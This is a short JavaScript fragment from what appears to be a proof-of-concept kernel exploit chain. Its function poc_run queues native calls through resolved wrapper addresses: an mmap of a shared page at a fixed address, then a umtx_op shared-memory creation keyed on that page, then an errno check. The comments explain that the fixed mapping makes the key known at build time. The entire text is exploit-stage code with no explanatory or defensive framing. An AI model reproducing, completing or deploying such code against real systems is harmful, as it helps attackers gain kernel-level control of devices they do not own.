// SHM create with a MAP_SHARED key page (the stage arena is private).
// mmap at a fixed address so the key is known at build time.
function poc_run() {
  const fixed = 0x300000000;
  const flags = 1 | 0x1000 | 0x10; // MAP_SHARED | MAP_ANON | MAP_FIXED
  return [
    {
      rax: SYSCALL.mmap,
      address: native_context.targets.syscall_wrapper,
      args: [fixed, 0x1000, PROT_READ | PROT_WRITE, flags, -1, 0],
      tag: 'mmap_shared',
    },
    {
      address: native_context.targets.umtx_op_fn,
      args: [0, 25, 1, fixed, 0],
      tag: 'umtx_shm_creat_shared',
    },
    { address: native_context.targets.errno_fn, args: [], tag: 'errno' },
  ];
}
